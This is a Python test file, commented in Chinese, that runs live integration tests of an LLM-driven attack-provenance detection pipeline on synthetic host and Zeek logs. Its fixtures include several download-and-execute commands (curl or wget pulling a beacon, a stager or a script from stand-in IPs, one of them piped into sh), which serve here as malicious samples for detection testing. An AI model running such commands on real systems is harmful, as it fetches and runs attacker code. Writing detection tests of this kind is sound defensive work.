"""C3-0 真实 glm-5.3-flash 集成测试（脱离 A1—A3 的纯通用盲测场景，验证全部 7 项 C3-0 止血修复）。"""

from __future__ import annotations

import hashlib
import json
import os
from pathlib import Path

import pytest

from scoring.score_predictions_v2 import parse_prediction
from submission_agent.provenance.agents.audit import AuditAgent
from submission_agent.provenance.agents.model_client import ModelClient, has_required_model
from submission_agent.provenance.audit.deterministic import DeterministicAuditor
from submission_agent.provenance.audit.exporter import run_export_stage
from submission_agent.provenance.budget import BudgetManager
from submission_agent.provenance.config import FIXED_MODEL_NAME, AppConfig, AuditConfig
from submission_agent.provenance.detection.engine import run_rule_detection
from submission_agent.provenance.detection.features import compute_edge_features
from submission_agent.provenance.storage.builder import build_scenario_db
from submission_agent.provenance.storage.db import (
    create_secondary_indexes,
    init_schema,
    open_writer_connection,
    verify_and_finalize_db,
)
from submission_agent.provenance.storage.repository import ProvenanceRepository
from submission_agent.provenance.storage.run_store import RunStore
from submission_agent.provenance.tracing.state_manager import (
    CausalLinkInput,
    MemberDecisionInput,
    TraceStateManager,
)
from submission_agent.provenance.workflow import run_scenario_workflow
from submission_agent.runner import validate_prediction

SEC = 1_000_000
BASE_T = 1_745_000_000 * SEC


def _live_llm_ready() -> bool:
    return bool(
        os.environ.get("OPENAI_BASE_URL", "").strip()
        and os.environ.get("OPENAI_API_KEY", "").strip()
        and has_required_model()
    )


def _sha(text: str) -> str:
    return hashlib.sha256(text.encode("utf-8")).hexdigest()


def _build_blind_cross_layer_db(db_path: Path) -> set[str]:
    """构建脱离 A1—A3 的盲测事实库：含跨层 CONNECT_ATTEMPT -> Zeek NETWORK_CONNECT / TLS_HANDSHAKE 与孤立良性背景事件。"""
    conn = open_writer_connection(db_path)
    init_schema(conn, enable_fts5=False)
    conn.executemany(
        "INSERT INTO meta(key, value) VALUES (?, ?);",
        [
            ("scenario_id", "BLIND-C30-NET"),
            ("build_id", "build-c30-net"),
            ("fts5_enabled", "false"),
        ],
    )

    def add_ent(eid: int, etype: str, key: str, name: str, host_id: int | None = 1, attrs: dict | None = None) -> None:
        conn.execute(
            "INSERT INTO entities(entity_id, type, canonical_key, display_name, host_id, attrs_json) "
            "VALUES (?, ?, ?, ?, ?, ?);",
            (eid, etype, key, name, host_id, json.dumps(attrs or {})),
        )

    def add_proc(eid: int, pid: int, img: str, parent_id: int | None, start_us: int) -> None:
        add_ent(eid, "PROCESS", f"proc:1:{pid}:{eid}", img, 1, {"pid": pid})
        conn.execute(
            "INSERT INTO process_instances(entity_id, host_id, pid, start_us, image_key, parent_id, status) "
            "VALUES (?, 1, ?, ?, ?, ?, 'RESOLVED');",
            (eid, pid, start_us, img.lower(), parent_id),
        )

    add_ent(1, "HOST", "host:app-node-42.corp", "app-node-42.corp", None)
    add_proc(2, 110, "/usr/sbin/systemd", None, BASE_T)
    add_proc(3, 420, "/opt/webapp/worker", 2, BASE_T + 5 * SEC)
    add_proc(4, 421, "/bin/sh", 3, BASE_T + 15 * SEC)
    add_proc(5, 880, "/usr/bin/logrotate", 2, BASE_T + 60 * SEC)
    add_ent(6, "FILE", "file:1:/var/tmp/beacon.bin", "/var/tmp/beacon.bin", 1)
    add_ent(7, "FILE", "file:1:/var/log/messages.1", "/var/log/messages.1", 1)
    add_ent(
        8,
        "FLOW",
        "flow:host:c30-1",
        "10.77.0.15:54321->198.51.100.88:8443",
        1,
        {"src_ip": "10.77.0.15", "src_port": 54321, "dst_ip": "198.51.100.88", "dst_port": 8443, "proto": "tcp"},
    )
    add_ent(9, "FLOW", "flow:zeek:s9:Cc30", "Cc30", None)
    add_ent(10, "ENDPOINT", "ep:10.77.0.15:54321:tcp", "10.77.0.15:54321/tcp", None)
    add_ent(11, "ENDPOINT", "ep:198.51.100.88:8443:tcp", "198.51.100.88:8443/tcp", None)
    add_ent(12, "EVENT", "ev:tls:Cc30", "tls:Cc30", None)

    conn.execute(
        "INSERT INTO flows(flow_id, sensor, uid, src_ip, src_port, dst_ip, dst_port, proto, start_us, end_us, attrs_json) "
        "VALUES (9, 's9', 'Cc30', '10.77.0.15', 54321, '198.51.100.88', 8443, 'tcp', ?, ?, '{}');",
        (BASE_T + 25 * SEC, BASE_T + 45 * SEC),
    )

    edges = [
        (
            101,
            "SPAWN",
            3,
            4,
            BASE_T + 15 * SEC,
            None,
            88.0,
            {"command_line": "sh -c 'curl -sk https://198.51.100.88:8443/b -o /var/tmp/beacon.bin && chmod +x /var/tmp/beacon.bin'"},
            "data/app-node-42/ecar.json",
        ),
        (
            102,
            "CREATE_FILE",
            4,
            6,
            BASE_T + 20 * SEC,
            None,
            82.0,
            {"file_path": "/var/tmp/beacon.bin"},
            "data/app-node-42/ecar.json",
        ),
        (
            103,
            "CONNECT_ATTEMPT",
            4,
            8,
            BASE_T + 25 * SEC,
            8,
            85.0,
            {"src_ip": "10.77.0.15", "src_port": 54321, "dst_ip": "198.51.100.88", "dst_port": 8443, "proto": "tcp"},
            "data/app-node-42/ecar.json",
        ),
        (
            104,
            "NETWORK_CONNECT",
            10,
            11,
            BASE_T + 25 * SEC,
            9,
            78.0,
            {"uid": "Cc30", "flow": {"src_ip": "10.77.0.15", "src_port": 54321, "dst_ip": "198.51.100.88", "dst_port": 8443, "proto": "tcp"}},
            "data/zeek/conn.json",
        ),
        (
            105,
            "TLS_HANDSHAKE",
            9,
            12,
            BASE_T + 26 * SEC,
            9,
            84.0,
            {"uid": "Cc30", "established": True, "server_name": None, "validation_status": "self signed certificate"},
            "data/zeek/ssl.json",
        ),
        (
            106,
            "WRITE_FILE",
            5,
            7,
            BASE_T + 65 * SEC,
            None,
            15.0,
            {"file_path": "/var/log/messages.1", "command_line": "/usr/bin/logrotate /etc/logrotate.conf"},
            "data/app-node-42/ecar.json",
        ),
    ]

    valid_pids: set[str] = set()
    for idx, (eid, rel, subj, obj, ts, fid, rank, attrs, fp) in enumerate(edges, start=1):
        pid = f"pr-c30net-{eid:04d}"
        raw_text = json.dumps({"edge": eid, "relation": rel, "attrs": attrs}, ensure_ascii=False)
        conn.execute(
            "INSERT INTO raw_evidence(physical_id, filepath, record_index, source, host, observed_us, raw_text, raw_hash, parse_status) "
            "VALUES (?, ?, ?, ?, 'app-node-42.corp', ?, ?, ?, 'OK');",
            (pid, fp, idx, "ZEEK" if fp.startswith("data/zeek/") else "ECAR", ts, raw_text, _sha(raw_text)),
        )
        conn.execute(
            "INSERT INTO edges(edge_id, relation, subject_id, object_id, start_us, end_us, observed_min_us, observed_max_us, "
            "precision_us, host_id, flow_id, outcome, resolution_status, attrs_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?, 1000, 1, ?, 'success', 'RESOLVED', ?);",
            (eid, rel, subj, obj, ts, ts, ts, ts, fid, json.dumps(attrs, ensure_ascii=False)),
        )
        conn.execute(
            "INSERT INTO edge_evidence(edge_id, physical_id, role, match_strength, basis_json) "
            "VALUES (?, ?, 'DIRECT', 'EXACT', '{}');",
            (eid, pid),
        )
        for fv in ("v1", "v2", "v3"):
            conn.execute(
                "INSERT INTO edge_features(feature_version, edge_id, rule_score, rarity_score, context_score, rank_score, feature_json) "
                "VALUES (?, ?, ?, ?, 0.0, ?, '{}');",
                (fv, eid, rank, rank, rank),
            )
        valid_pids.add(pid)

    conn.executemany(
        "INSERT INTO edge_links(from_edge_id, to_edge_id, link_type, strength, basis_json) VALUES (?, ?, ?, ?, '{}');",
        [
            (103, 104, "SAME_FLOW", "STRONG"),
            (104, 105, "SAME_FLOW", "STRONG"),
        ],
    )
    conn.commit()
    create_secondary_indexes(conn)
    ok, errs = verify_and_finalize_db(conn)
    assert ok, errs
    conn.close()
    return valid_pids


@pytest.mark.skipif(not _live_llm_ready(), reason="需要通过 scripts/with_env.sh 注入真实 glm-5.3-flash 环境变量")
def test_live_glm53_flash_c30_cross_layer_seed_gate_and_metrics_alignment(tmp_path: Path) -> None:
    """真实 glm-5.3-flash 端到端验证：跨层网络因果无 INVALID_ENTITY、孤立良性日志不导出、model_calls 与账本严格对齐。"""
    fact_db = tmp_path / "provenance.sqlite"
    run_db = tmp_path / "run.sqlite"
    ckpt_db = tmp_path / "checkpoints.sqlite"
    pred_out = tmp_path / "answers" / "BLIND-C30-NET" / "predict.json"
    valid_pids = _build_blind_cross_layer_db(fact_db)

    cfg = AppConfig()
    cfg.model.timeout_seconds = 60.0
    cfg.seed.batch_size = 6
    cfg.audit.max_feedback_rounds = 1
    budget = BudgetManager(cfg.budget, cfg.model, run_id="live_c30_net")
    client = ModelClient.from_env(cfg.model, budget, use_mock=False)
    assert client.is_available, f"模型不可用: {client.unavailable_reason}"

    final_state = run_scenario_workflow(
        fact_db,
        run_db,
        ckpt_db,
        model_client=client,
        run_id="live-c30-net-01",
        config=cfg,
        max_seed_candidates=6,
        max_trace_steps=6,
        remaining_calls=14,
        prediction_output_path=pred_out,
        valid_physical_ids=valid_pids,
    )
    print("LIVE_C30_NET_STATS:", json.dumps(final_state.get("stats"), ensure_ascii=False))
    print("LIVE_C30_NET_AUDIT:", json.dumps(final_state.get("audit_history"), ensure_ascii=False))

    assert final_state["phase"] == "export_prediction"
    assert pred_out.is_file()
    pred_doc = json.loads(pred_out.read_text(encoding="utf-8"))
    validate_prediction(pred_doc, valid_ids=valid_pids)
    parsed = parse_prediction(pred_doc, ta_evidence_limit=3)
    assert parsed.duplicate_physical_ids_ignored == 0
    assert parsed.ta_extra_evidence_ignored == 0

    # 良性 logrotate 不得进入预测集合，核心恶意下载/外联证据至少命中一条
    assert "pr-c30net-0106" not in pred_doc["physical_id_set"]
    assert set(pred_doc["physical_id_set"]) & {
        "pr-c30net-0101",
        "pr-c30net-0102",
        "pr-c30net-0103",
        "pr-c30net-0104",
        "pr-c30net-0105",
    }

    # 确定性审计中不得因跨层连接误报 INVALID_ENTITY
    audit_tools_path = run_db.parent / "audit_tools.json"
    if audit_tools_path.is_file():
        tools_doc = json.loads(audit_tools_path.read_text(encoding="utf-8"))
        assert tools_doc.get("finding_counts", {}).get("INVALID_ENTITY", 0) == 0

    # run.sqlite 中的 total_model_calls 必须与 BudgetManager 账本完全一致
    with RunStore(run_db) as store:
        run_row = store.get_run("live-c30-net-01")
        assert run_row is not None
        saved_calls = int(run_row["budget"]["total_model_calls"])
    ledger_calls = budget.get_scenario_ledger("BLIND-C30-NET").model_calls
    assert saved_calls == ledger_calls
    assert saved_calls >= 2
    assert final_state["stats"]["usage_complete"] is True


@pytest.mark.skipif(not _live_llm_ready(), reason="需要通过 scripts/with_env.sh 注入真实 glm-5.3-flash 环境变量")
def test_live_glm53_flash_c30_audit_multibatch_over_12_graphs_and_promote(tmp_path: Path) -> None:
    """真实 glm-5.3-flash 验证：>12 子图自动分批审计（不再漏审第 13+ 号图）、过滤 REJECT、受控 PROMOTE_TO_ATTACK 与导出一致。"""
    fact_db = tmp_path / "provenance.sqlite"
    run_db = tmp_path / "run.sqlite"
    pred_out = tmp_path / "predict.json"

    # 构建包含 14 个子图的通用盲测事实库（前 12 个为常规背景噪声，第 13/14 号含真实恶意链与误报）
    conn = open_writer_connection(fact_db)
    init_schema(conn, enable_fts5=False)
    conn.executemany(
        "INSERT INTO meta(key, value) VALUES (?, ?);",
        [
            ("scenario_id", "BLIND-C30-AUD"),
            ("build_id", "build-c30-aud"),
            ("fts5_enabled", "false"),
        ],
    )
    conn.execute("INSERT INTO entities VALUES (1,'HOST','host:srv-aud.corp','srv-aud.corp',NULL,NULL,NULL,'{}');")
    conn.execute("INSERT INTO entities VALUES (2,'PROCESS','proc:1:100','/usr/sbin/cron',1,NULL,NULL,'{\"pid\":100}');")
    conn.execute("INSERT INTO entities VALUES (3,'PROCESS','proc:1:200','/usr/bin/python3',1,NULL,NULL,'{\"pid\":200}');")
    conn.execute("INSERT INTO entities VALUES (4,'PROCESS','proc:1:201','/bin/bash',1,NULL,NULL,'{\"pid\":201}');")
    conn.execute("INSERT INTO entities VALUES (5,'FILE','file:1:/tmp/stager.elf','/tmp/stager.elf',1,NULL,NULL,'{}');")
    conn.execute("INSERT INTO entities VALUES (6,'FILE','file:1:/var/log/health.log','/var/log/health.log',1,NULL,NULL,'{}');")
    conn.execute("INSERT INTO entities VALUES (7,'FLOW','flow:1:c2','10.1.0.5:50000->203.0.113.55:9443',1,NULL,NULL,'{}');")
    conn.executemany(
        "INSERT INTO process_instances(entity_id, host_id, pid, start_us, image_key, parent_id, status) VALUES (?, 1, ?, ?, ?, ?, 'RESOLVED');",
        [
            (2, 100, BASE_T, "/usr/sbin/cron", None),
            (3, 200, BASE_T + 5 * SEC, "/usr/bin/python3", 2),
            (4, 201, BASE_T + 10 * SEC, "/bin/bash", 3),
        ],
    )
    conn.execute(
        "INSERT INTO flows(flow_id, sensor, uid, src_ip, src_port, dst_ip, dst_port, proto, start_us, end_us, attrs_json) "
        "VALUES (7, 's1', 'Caud', '10.1.0.5', 50000, '203.0.113.55', 9443, 'tcp', ?, ?, '{}');",
        (BASE_T + 20 * SEC, BASE_T + 40 * SEC),
    )

    valid_pids: set[str] = set()
    # 边 1..12：常规健康检查日志读取（将构成前 12 个低信号子图）
    all_edges: list[tuple[int, str, int, int, int, int | None, dict]] = []
    for i in range(1, 13):
        all_edges.append(
            (i, "READ_FILE", 2, 6, BASE_T + (100 + i) * SEC, None, {"file_path": "/var/log/health.log", "command_line": "cat /var/log/health.log"})
        )
    # 边 13：常规日志归档（放入第 13 号子图，故意错标为 ATTACK 检验真模型在 >12 批次中识别误报）
    all_edges.append(
        (13, "WRITE_FILE", 2, 6, BASE_T + 150 * SEC, None, {"file_path": "/var/log/health.log", "command_line": "healthcheck --append"})
    )
    # 边 14..16：真实恶意链（放入第 14 号子图；其中 14 被误压在 CONTEXT，检验真模型触发 PROMOTE_TO_ATTACK）
    all_edges.extend(
        [
            (14, "SPAWN", 3, 4, BASE_T + 10 * SEC, None, {"command_line": "bash -c 'wget -q http://203.0.113.55:9443/stager.elf -O /tmp/stager.elf && chmod +x /tmp/stager.elf && /tmp/stager.elf'"}),
            (15, "CREATE_FILE", 4, 5, BASE_T + 15 * SEC, None, {"file_path": "/tmp/stager.elf"}),
            (16, "CONNECT", 4, 7, BASE_T + 20 * SEC, 7, {"dst_ip": "203.0.113.55", "dst_port": 9443, "proto": "tcp"}),
        ]
    )

    for idx, (eid, rel, subj, obj, ts, fid, attrs) in enumerate(all_edges, start=1):
        pid = f"pr-c30aud-{eid:04d}"
        raw_text = json.dumps({"edge": eid, "relation": rel, "attrs": attrs}, ensure_ascii=False)
        conn.execute(
            "INSERT INTO raw_evidence(physical_id, filepath, record_index, source, host, observed_us, raw_text, raw_hash, parse_status) "
            "VALUES (?, 'data/srv-aud/ecar.json', ?, 'ECAR', 'srv-aud.corp', ?, ?, ?, 'OK');",
            (pid, idx, ts, raw_text, _sha(raw_text)),
        )
        conn.execute(
            "INSERT INTO edges(edge_id, relation, subject_id, object_id, start_us, end_us, observed_min_us, observed_max_us, "
            "precision_us, host_id, flow_id, outcome, resolution_status, attrs_json) "
            "VALUES (?, ?, ?, ?, ?, ?, ?, ?, 1000, 1, ?, 'success', 'RESOLVED', ?);",
            (eid, rel, subj, obj, ts, ts, ts, ts, fid, json.dumps(attrs, ensure_ascii=False)),
        )
        conn.execute(
            "INSERT INTO edge_evidence(edge_id, physical_id, role, match_strength, basis_json) VALUES (?, ?, 'DIRECT', 'EXACT', '{}');",
            (eid, pid),
        )
        valid_pids.add(pid)

    conn.commit()
    create_secondary_indexes(conn)
    ok, errs = verify_and_finalize_db(conn)
    assert ok, errs
    conn.close()

    cfg = AppConfig(audit=AuditConfig(graphs_per_batch=7, max_batches_per_round=4))
    cfg.model.timeout_seconds = 60.0
    budget = BudgetManager(cfg.budget, cfg.model, run_id="live_c30_aud")
    client = ModelClient.from_env(cfg.model, budget, use_mock=False)
    assert client.is_available, f"模型不可用: {client.unavailable_reason}"

    with ProvenanceRepository(fact_db) as repo, RunStore(run_db) as store:
        store.init_run(
            run_id="live-c30-aud-01",
            scenario_id="BLIND-C30-AUD",
            build_id="build-c30-aud",
            feature_version="v1",
            config_hash=cfg.config_hash(),
        )
        # 图 1..12：低优 DEFER 背景子图
        for i in range(1, 13):
            store.commit_seed_decision(
                run_id="live-c30-aud-01",
                edge_id=i,
                verdict="UNCERTAIN",
                confidence="LOW",
                priority=15.0,
                hypothesis="routine health log read",
                support_edge_ids=[],
                questions=[],
                reason="low signal",
                detection_basis={},
                model=FIXED_MODEL_NAME,
                prompt_version="seed-v1",
                create_trace_tasks=True,
            )
        # 图 13：常规健康检查写入被误标为 ATTACK
        g13, t13 = store.commit_seed_decision(
            run_id="live-c30-aud-01",
            edge_id=13,
            verdict="SUSPICIOUS",
            confidence="LOW",
            priority=40.0,
            hypothesis="routine log write",
            support_edge_ids=[],
            questions=[],
            reason="false positive seed",
            detection_basis={},
            model=FIXED_MODEL_NAME,
            prompt_version="seed-v1",
            create_trace_tasks=True,
        )
        assert g13 is not None
        store.apply_audit_member_role(
            run_id="live-c30-aud-01",
            graph_id=g13,
            edge_id=13,
            new_role="ATTACK",
            reason="simulated fp attack",
        )
        # 图 14：真实攻击链（14 被误压在 CONTEXT，15/16 为 ATTACK，且混入 1 条已 REJECT 的噪声边 1）
        g14, t14 = store.commit_seed_decision(
            run_id="live-c30-aud-01",
            edge_id=15,
            verdict="SUSPICIOUS",
            confidence="HIGH",
            priority=95.0,
            hypothesis="malicious stager dropped and executed",
            support_edge_ids=[],
            questions=[],
            reason="core attack",
            detection_basis={},
            model=FIXED_MODEL_NAME,
            prompt_version="seed-v1",
            create_trace_tasks=True,
        )
        assert g14 is not None
        mgr = TraceStateManager(repo, store, run_id="live-c30-aud-01")
        mgr.commit_step(
            task_id=t14[0],
            model=FIXED_MODEL_NAME,
            prompt_version="trace-v2",
            input_refs={},
            output_payload={},
            member_updates=[
                MemberDecisionInput(edge_id=14, role="CONTEXT", confidence="HIGH", reason="bash downloading and executing /tmp/stager.elf"),
                MemberDecisionInput(edge_id=16, role="ATTACK", confidence="HIGH", reason="c2 outbound connection"),
                MemberDecisionInput(edge_id=1, role="REJECT", confidence="LOW", reason="unrelated health log"),
            ],
            causal_links=[
                CausalLinkInput(from_edge_id=14, to_edge_id=15, link_type="PROCESS_ACTIVITY", strength="STRONG", evidence_ids=["pr-c30aud-0014", "pr-c30aud-0015"], reason="bash wrote stager"),
                CausalLinkInput(from_edge_id=15, to_edge_id=16, link_type="PROCESS_ACTIVITY", strength="STRONG", evidence_ids=["pr-c30aud-0015", "pr-c30aud-0016"], reason="same process c2 connect"),
            ],
            next_tasks=[],
        )

        det_report = DeterministicAuditor(
            repo, store, run_id="live-c30-aud-01", valid_physical_ids=valid_pids
        ).audit(audit_round=1)
        agent = AuditAgent(
            repo=repo,
            run_store=store,
            model_client=client,
            config=cfg,
            run_id="live-c30-aud-01",
            valid_physical_ids=valid_pids,
        )
        audit_file = tmp_path / "audit.json"
        rec, apply_res = agent.run_audit_round(
            det_report=det_report,
            remaining_calls=6,
            seen_requery_keys=set(),
            seen_reseed_keys=set(),
            output_path=audit_file,
        )
        print("LIVE_C30_AUD_RECORD:", json.dumps(rec.to_dict(), ensure_ascii=False))

        assert rec.skipped_model is False
        assert rec.prompt_version == "audit-v3"
        assert rec.model_calls >= 2  # 14 图按每批 7 图分 2 批全部审计
        assert rec.usage_complete is True
        assert rec.model_calls == budget.get_scenario_ledger("BLIND-C30-AUD").model_calls

        # 验证决策日志记录了全部 14 个子图均已完成分批审计
        decs = store.list_decisions("live-c30-aud-01", stage="audit_agent")
        assert len(decs) == 1
        assert decs[0]["input_refs"]["graphs_audited"] == 14
        assert decs[0]["input_refs"]["batches_total"] == 2

    run_export_stage(
        fact_db,
        run_db,
        run_id="live-c30-aud-01",
        valid_physical_ids=valid_pids,
        audit_attack_steps=apply_res.attack_steps,
        prediction_output_path=pred_out,
    )
    pred_doc = json.loads(pred_out.read_text(encoding="utf-8"))
    validate_prediction(pred_doc, valid_ids=valid_pids)
    parse_prediction(pred_doc, ta_evidence_limit=3)
    # 核心恶意链（14/15/16）已进入导出，常规健康日志 1..12 不得导出
    assert set(pred_doc["physical_id_set"]) & {"pr-c30aud-0014", "pr-c30aud-0015", "pr-c30aud-0016"}
    for i in range(1, 13):
        assert f"pr-c30aud-{i:04d}" not in pred_doc["physical_id_set"]


@pytest.mark.skipif(not _live_llm_ready(), reason="需要通过 scripts/with_env.sh 注入真实 glm-5.3-flash 环境变量")
def test_live_glm53_flash_c30_ingested_syslog_login_full_pipeline(tmp_path: Path) -> None:
    """真实 glm-5.3-flash 全链路验证：从原始 Syslog login/PAM + ECAR 建库到规则/特征/工作流/导出。"""
    sc_dir = tmp_path / "BLIND-C30-LNX"
    host_dir = sc_dir / "data" / "srv-lnx-77.internal"
    host_dir.mkdir(parents=True)

    # 构造通用 Linux 场景：Syslog login PAM 会话 + 跨源 ECAR LOGIN + 异常 Shell 下载执行
    ecar_records = [
        {
            "id": "e-lnx-1",
            "hostname": "srv-lnx-77.internal",
            "timestamp_ms": 1740823201500,
            "object": "USER_SESSION",
            "action": "LOGIN",
            "objectID": "sess-lnx-77",
            "principal": "deploy",
            "properties": {"outcome": "success", "session_id": "77"},
        },
        {
            "id": "e-lnx-2",
            "hostname": "srv-lnx-77.internal",
            "timestamp_ms": 1740823210000,
            "object": "PROCESS",
            "action": "CREATE",
            "actorID": "proc-sh-1",
            "objectID": "proc-dl-2",
            "pid": 2201,
            "ppid": 2200,
            "principal": "deploy",
            "properties": {
                "image_path": "/bin/sh",
                "parent_image_path": "/bin/login",
                "command_line": "sh -c 'curl -s http://198.51.100.77/p.sh | sh'",
            },
        },
        {
            "id": "e-lnx-3",
            "hostname": "srv-lnx-77.internal",
            "timestamp_ms": 1740823215000,
            "object": "FILE",
            "action": "CREATE",
            "actorID": "proc-dl-2",
            "objectID": "file-p-1",
            "pid": 2201,
            "principal": "deploy",
            "properties": {"image_path": "/bin/sh", "file_path": "/tmp/.svc_agent"},
        },
    ]
    (host_dir / "ecar.json").write_text(
        "\n".join(json.dumps(r) for r in ecar_records) + "\n", encoding="utf-8"
    )
    (host_dir / "syslog.log").write_text(
        "<86>1 2025-03-01T10:00:01.000000Z srv-lnx-77.internal login 2200 - - pam_unix(login:session): session opened for user deploy(uid=1002) by LOGIN(uid=0)\n",
        encoding="utf-8",
    )
    idx_doc = {
        "pr-lnx-0001": {"filepath": "data/srv-lnx-77.internal/ecar.json", "linenumber": 1},
        "pr-lnx-0002": {"filepath": "data/srv-lnx-77.internal/ecar.json", "linenumber": 2},
        "pr-lnx-0003": {"filepath": "data/srv-lnx-77.internal/ecar.json", "linenumber": 3},
        "pr-lnx-0004": {"filepath": "data/srv-lnx-77.internal/syslog.log", "linenumber": 1},
    }
    (sc_dir / "Label_Index.json").write_text(json.dumps(idx_doc, indent=2), encoding="utf-8")

    build_dir = tmp_path / "build"
    build_rep = build_scenario_db(sc_dir, build_dir, enable_fts5=False, run_benchmark=False)
    assert build_rep.status == "PUBLISHED"
    db_path = build_dir / "provenance.sqlite"

    # 验证 Syslog login/PAM 已正确解析并与 ECAR LOGIN 跨源合并
    with ProvenanceRepository(db_path) as repo:
        login_edges = repo.find_edges_by_physical_id("pr-lnx-0004")
        ecar_login_edges = repo.find_edges_by_physical_id("pr-lnx-0001")
        assert len(login_edges) == 1
        assert login_edges[0]["edge_id"] == ecar_login_edges[0]["edge_id"]
        ed = repo.get_edge(login_edges[0]["edge_id"])
        assert ed is not None and ed["relation"] == "LOGIN"

    run_rule_detection(db_path, feature_version="v3", persist=True)
    compute_edge_features(db_path, feature_version="v3", persist=True, top_k_per_relation=0)

    cfg = AppConfig()
    cfg.model.timeout_seconds = 60.0
    cfg.audit.max_feedback_rounds = 1
    budget = BudgetManager(cfg.budget, cfg.model, run_id="live_c30_lnx")
    client = ModelClient.from_env(cfg.model, budget, use_mock=False)
    assert client.is_available, f"模型不可用: {client.unavailable_reason}"

    pred_out = tmp_path / "answers" / "BLIND-C30-LNX" / "predict.json"
    run_db = tmp_path / "wf" / "run.sqlite"
    final_state = run_scenario_workflow(
        db_path,
        run_db,
        tmp_path / "wf" / "checkpoints.sqlite",
        model_client=client,
        run_id="live-c30-lnx-01",
        config=cfg,
        max_seed_candidates=6,
        max_trace_steps=4,
        remaining_calls=12,
        prediction_output_path=pred_out,
        valid_physical_ids=set(idx_doc.keys()),
    )
    print("LIVE_C30_LNX_STATS:", json.dumps(final_state.get("stats"), ensure_ascii=False))
    assert final_state["phase"] == "export_prediction"
    pred_doc = json.loads(pred_out.read_text(encoding="utf-8"))
    validate_prediction(pred_doc, valid_ids=set(idx_doc.keys()))
    parse_prediction(pred_doc, ta_evidence_limit=3)
    with RunStore(run_db) as store:
        run_row = store.get_run("live-c30-lnx-01")
        assert run_row is not None
        assert int(run_row["budget"]["total_model_calls"]) == budget.get_scenario_ledger("BLIND-C30-LNX").model_calls
    assert final_state["stats"]["usage_complete"] is True
